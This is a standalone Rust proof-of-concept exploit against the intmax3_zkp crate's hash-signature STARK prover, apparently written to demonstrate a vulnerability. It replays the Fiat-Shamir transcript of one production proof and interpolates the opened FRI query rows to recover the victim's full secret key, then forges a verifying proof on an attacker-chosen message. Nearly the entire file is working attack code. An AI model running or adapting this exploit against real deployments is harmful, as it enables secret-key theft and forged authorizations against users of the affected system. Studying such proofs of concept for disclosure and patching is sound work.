//! Standalone PoC: Full 278-bit `BabyBearSecretKey` (`sk_b`) recovery from a single
//! unmodified production `Poseidon2HashSigAir` proof (`prove_hash_sig`), followed by
//! forging a valid production proof for an arbitrary attacker-chosen message under
//! the victim's `pk_b`.
//!
//! Runs against the completely unmodified `intmax3_zkp` crate (no patches, no feature flags).

use std::collections::BTreeSet;

use intmax3_zkp::regev::hash_sig::{
    BabyBearSecretKey, DIGEST_LIMBS, MSG_LIMBS, Poseidon2HashSigAir, SK_LIMBS,
    babybear_poseidon2_air,
};
use intmax3_zkp::regev::{RegevSecurityLevel, prove_hash_sig, verify_hash_sig};
use keccak_hash::keccak;
use p3_air_05::BaseAir;
use p3_batch_stark::config::StarkGenericConfig as _;
use p3_batch_stark::proof::BatchProof;
use p3_field_05::{BasedVectorSpace, Field, PrimeCharacteristicRing, PrimeField32, TwoAdicField};
use regev_plonky3::config::zk_config;
use regev_plonky3::regev::F;
use regev_plonky3::{Challenge, RegevZkStarkConfig};

const LOG_BLOWUP: usize = 2; // ZkFriSpec::PRODUCTION.log_blowup
const COMMIT_POW_BITS: usize = 8; // ZkFriSpec::PRODUCTION.commit_proof_of_work_bits
const QUERY_POW_BITS: usize = 16; // ZkFriSpec::PRODUCTION.query_proof_of_work_bits
const BABYBEAR_ORDER: u32 = F::ORDER_U32;
const BABYBEAR_MASK: u32 = (1u32 << 31) - 1;

/// Exact byte-level mirror of `regev_plonky3::config::ZkChallenger`:
/// `SerializingChallenger32<BabyBear, HashChallenger<u8, Keccak256Hash, 32>>`.
///
/// Implemented directly using `keccak_hash::keccak` so this example compiles
/// without adding `p3-challenger` 0.5.3 to `Cargo.toml`.
#[derive(Clone)]
struct KeccakTranscript {
    input_buffer: Vec<u8>,
    output_buffer: Vec<u8>,
}

impl KeccakTranscript {
    fn new() -> Self {
        Self {
            input_buffer: Vec::new(),
            output_buffer: Vec::new(),
        }
    }

    fn observe_bytes(&mut self, bytes: &[u8]) {
        self.output_buffer.clear();
        self.input_buffer.extend_from_slice(bytes);
    }

    fn observe_f(&mut self, value: F) {
        self.observe_bytes(&value.to_unique_u32().to_le_bytes());
    }

    fn observe_slice(&mut self, values: &[F]) {
        for &v in values {
            self.observe_f(v);
        }
    }

    fn observe_ext4(&mut self, value: Challenge) {
        self.observe_slice(value.as_basis_coefficients_slice());
    }

    fn observe_ext4_slice(&mut self, values: &[Challenge]) {
        for &v in values {
            self.observe_ext4(v);
        }
    }

    fn observe_base_as_ext4(&mut self, value: F) {
        self.observe_ext4(Challenge::from(value));
    }

    fn observe_cap(&mut self, roots: &[[u64; 4]]) {
        for digest in roots {
            for &word in digest {
                self.observe_bytes(&word.to_le_bytes());
            }
        }
    }

    fn flush(&mut self) {
        let digest = keccak(&self.input_buffer).0;
        self.input_buffer.clear();
        self.input_buffer.extend_from_slice(&digest);
        self.output_buffer.clear();
        self.output_buffer.extend_from_slice(&digest);
    }

    fn sample_byte(&mut self) -> u8 {
        if self.output_buffer.is_empty() {
            self.flush();
        }
        self.output_buffer
            .pop()
            .expect("output buffer must be non-empty after flush")
    }

    fn sample_u32(&mut self) -> u32 {
        let bytes = [
            self.sample_byte(),
            self.sample_byte(),
            self.sample_byte(),
            self.sample_byte(),
        ];
        u32::from_le_bytes(bytes)
    }

    fn sample_base(&mut self) -> F {
        loop {
            let v = self.sample_u32() & BABYBEAR_MASK;
            if v < BABYBEAR_ORDER {
                return F::from_u32(v);
            }
        }
    }

    fn sample_ext4(&mut self) {
        for _ in 0..4 {
            let _ = self.sample_base();
        }
    }

    fn sample_bits(&mut self, bits: usize) -> usize {
        (self.sample_u32() as usize) & ((1usize << bits) - 1)
    }

    fn check_witness(&mut self, bits: usize, witness: F) -> bool {
        if bits == 0 {
            return true;
        }
        self.observe_f(witness);
        self.sample_bits(bits) == 0
    }
}

fn observe_instance_binding(
    ch: &mut KeccakTranscript,
    log_ext_degree: usize,
    log_degree: usize,
    width: usize,
    n_quotient_chunks: usize,
) {
    ch.observe_base_as_ext4(F::from_usize(log_ext_degree));
    ch.observe_base_as_ext4(F::from_usize(log_degree));
    ch.observe_base_as_ext4(F::from_usize(width));
    ch.observe_base_as_ext4(F::from_usize(n_quotient_chunks));
}

fn reverse_bits_len(x: usize, bit_len: usize) -> usize {
    if bit_len == 0 {
        0
    } else {
        x.reverse_bits() >> (usize::BITS as usize - bit_len)
    }
}

fn make_message(tag: u32) -> [F; MSG_LIMBS] {
    core::array::from_fn(|i| F::from_u32((tag.wrapping_add(i as u32 * 0x101)) & 0xffff))
}

fn main() {
    // Derive layout offsets strictly from public APIs.
    let poseidon2_cols = BaseAir::<F>::width(&babybear_poseidon2_air());
    let hash_sig_cols = BaseAir::<F>::width(&Poseidon2HashSigAir::new());
    let sel_cols = hash_sig_cols - poseidon2_cols - SK_LIMBS;
    let sk_col_offset = poseidon2_cols + sel_cols;

    // 1. Victim holds a 278-bit BabyBearSecretKey and produces ONE production proof.
    let victim_limbs: [u32; SK_LIMBS] = [
        1999511539, 1588464357, 1163067089, 525448107, 28118701, 562086683, 491138928, 1798852223,
        966119923,
    ];
    let victim_sk = BabyBearSecretKey::from_canonical_limbs(victim_limbs)
        .expect("valid canonical victim secret key");
    let victim_pk = victim_sk.public_key();
    let original_m = make_message(0x42);

    let (proof_bytes, pvs) = prove_hash_sig(RegevSecurityLevel::Production, &victim_sk, &original_m)
        .expect("production prove_hash_sig");
    verify_hash_sig(RegevSecurityLevel::Production, &proof_bytes, &pvs)
        .expect("honest proof must verify");

    // 2. Attacker observes ONLY public `proof_bytes` and public values `[pk_b || m]`.
    let proof: BatchProof<RegevZkStarkConfig> =
        postcard::from_bytes(&proof_bytes).expect("decode BatchProof");
    let config = zk_config();
    let is_zk = config.is_zk(); // 1
    let log_ext_degree = proof.degree_bits[0]; // 4
    let log_degree = log_ext_degree - is_zk; // 3 (HASH_SIG_HEIGHT = 8)
    let n_chunks = proof.opened_values.instances[0]
        .base_opened_values
        .quotient_chunks
        .len();

    // Replay the exact public verifier Fiat-Shamir transcript.
    let mut ch = KeccakTranscript::new();
    ch.observe_base_as_ext4(F::from_usize(1)); // n_instances = 1
    observe_instance_binding(&mut ch, log_ext_degree, log_degree, hash_sig_cols, n_chunks);
    ch.observe_cap(proof.commitments.main.roots());
    ch.observe_slice(&pvs);
    ch.observe_base_as_ext4(F::from_usize(0)); // pre_w = 0
    ch.sample_ext4(); // alpha
    ch.observe_cap(proof.commitments.quotient_chunks.roots());
    ch.observe_cap(
        proof
            .commitments
            .random
            .as_ref()
            .expect("zk proof has random commitment")
            .roots(),
    );
    ch.sample_ext4(); // zeta

    // Observe opened values in the exact order of HidingFriPcs::verify -> TwoAdicFriPcs::verify.
    let (ref rand_cws, ref fri_proof) = proof.opening_proof;
    let inst_ov = &proof.opened_values.instances[0].base_opened_values;

    // Round 0: random poly at zeta
    {
        let mut v = inst_ov.random.clone().expect("zk proof has random opening");
        v.extend_from_slice(&rand_cws[0][0][0]);
        ch.observe_ext4_slice(&v);
    }
    // Round 1: main trace (local at zeta, next at zeta_next)
    {
        let mut v0 = inst_ov.trace_local.clone();
        v0.extend_from_slice(&rand_cws[1][0][0]);
        ch.observe_ext4_slice(&v0);

        let mut v1 = inst_ov
            .trace_next
            .clone()
            .expect("hash-sig AIR opens next row");
        v1.extend_from_slice(&rand_cws[1][0][1]);
        ch.observe_ext4_slice(&v1);
    }
    // Round 2: quotient chunks at zeta
    for (c_idx, chunk) in inst_ov.quotient_chunks.iter().enumerate() {
        let mut v = chunk.clone();
        v.extend_from_slice(&rand_cws[2][c_idx][0]);
        ch.observe_ext4_slice(&v);
    }

    // FRI transcript replay (PoW checks confirm bit-exact synchronization with ZkChallenger).
    ch.sample_ext4(); // fri_alpha
    let log_arities: Vec<usize> = fri_proof.query_proofs[0]
        .commit_phase_openings
        .iter()
        .map(|o| o.log_arity as usize)
        .collect();
    for (comm, &witness) in fri_proof
        .commit_phase_commits
        .iter()
        .zip(&fri_proof.commit_pow_witnesses)
    {
        ch.observe_cap(comm.roots());
        assert!(
            ch.check_witness(COMMIT_POW_BITS, witness),
            "commit PoW witness mismatch (transcript out of sync)"
        );
        ch.sample_ext4(); // beta
    }
    ch.observe_ext4_slice(&fri_proof.final_poly);
    for &la in &log_arities {
        ch.observe_f(F::from_usize(la));
    }
    assert!(
        ch.check_witness(QUERY_POW_BITS, fri_proof.query_pow_witness),
        "query PoW witness mismatch (transcript out of sync)"
    );

    // 3. Collect distinct (x_k, opened_main_row) pairs from the 42 FRI queries.
    let log_global_max_height: usize = log_arities.iter().sum::<usize>() + LOG_BLOWUP;
    let log_main_lde_height = log_ext_degree + LOG_BLOWUP; // 4 + 2 = 6 (domain size 64)
    let height_shift = log_global_max_height - log_main_lde_height;
    let omega = F::two_adic_generator(log_main_lde_height);

    let mut seen = BTreeSet::new();
    let mut xs: Vec<F> = Vec::new();
    let mut rows: Vec<Vec<F>> = Vec::new();
    for qp in &fri_proof.query_proofs {
        let query_index = ch.sample_bits(log_global_max_height);
        let main_idx = query_index >> height_shift;
        if seen.insert(main_idx) {
            let x =
                F::GENERATOR * omega.exp_u64(reverse_bits_len(main_idx, log_main_lde_height) as u64);
            // Round 0 = random commitment, Round 1 = main trace commitment.
            let opened_row = qp.input_proof[1].opened_values[0].clone();
            xs.push(x);
            rows.push(opened_row);
        }
    }

    let degree_bound = 1usize << log_ext_degree; // 2 * HASH_SIG_HEIGHT = 16
    println!(
        "PoC: recovered {} distinct LDE points (only {} needed to uniquely determine deg-<{} poly)",
        xs.len(),
        degree_bound,
        degree_bound
    );
    assert!(
        xs.len() >= degree_bound,
        "need at least {degree_bound} distinct points, got {}",
        xs.len()
    );

    // 4. Lagrange-interpolate each of the 9 secret-key columns at X = 1 (row 0 of trace domain H).
    let xs16 = &xs[..degree_bound];
    let eval_target = F::ONE;
    let mut lagrange_weights = vec![F::ZERO; degree_bound];
    for i in 0..degree_bound {
        let mut num = F::ONE;
        let mut den = F::ONE;
        for j in 0..degree_bound {
            if i != j {
                num *= eval_target - xs16[j];
                den *= xs16[i] - xs16[j];
            }
        }
        lagrange_weights[i] = num * den.inverse();
    }

    let mut recovered_limbs = [0u32; SK_LIMBS];
    for (limb_idx, out) in recovered_limbs.iter_mut().enumerate() {
        let col = sk_col_offset + limb_idx;
        let mut val = F::ZERO;
        for i in 0..degree_bound {
            val += lagrange_weights[i] * rows[i][col];
        }
        *out = val.as_canonical_u32();
    }

    let recovered_sk = BabyBearSecretKey::from_canonical_limbs(recovered_limbs)
        .expect("recovered limbs must form a valid BabyBearSecretKey");
    assert_eq!(
        recovered_limbs, victim_limbs,
        "recovered sk_b must match victim sk_b limb-for-limb"
    );
    assert_eq!(
        recovered_sk.public_key().digest,
        victim_pk.digest,
        "recovered public key must match victim pk_b"
    );
    println!(
        "PoC: EXACT 278-bit BabyBearSecretKey RECOVERED: {:?}",
        recovered_limbs
    );

    // 5. Forge a brand-new production hash-sig proof on an arbitrary attacker-chosen message.
    let forged_m = make_message(0xff);
    assert_ne!(forged_m, original_m);
    let (forged_proof, forged_pvs) =
        prove_hash_sig(RegevSecurityLevel::Production, &recovered_sk, &forged_m)
            .expect("forged prove_hash_sig");
    verify_hash_sig(RegevSecurityLevel::Production, &forged_proof, &forged_pvs)
        .expect("forged production hash-sig proof must verify against victim pk_b");
    assert_eq!(&forged_pvs[0..DIGEST_LIMBS], &victim_pk.digest[..]);
    println!("PoC: FORGED production hash-sig proof verified for victim's pk_b!");
}
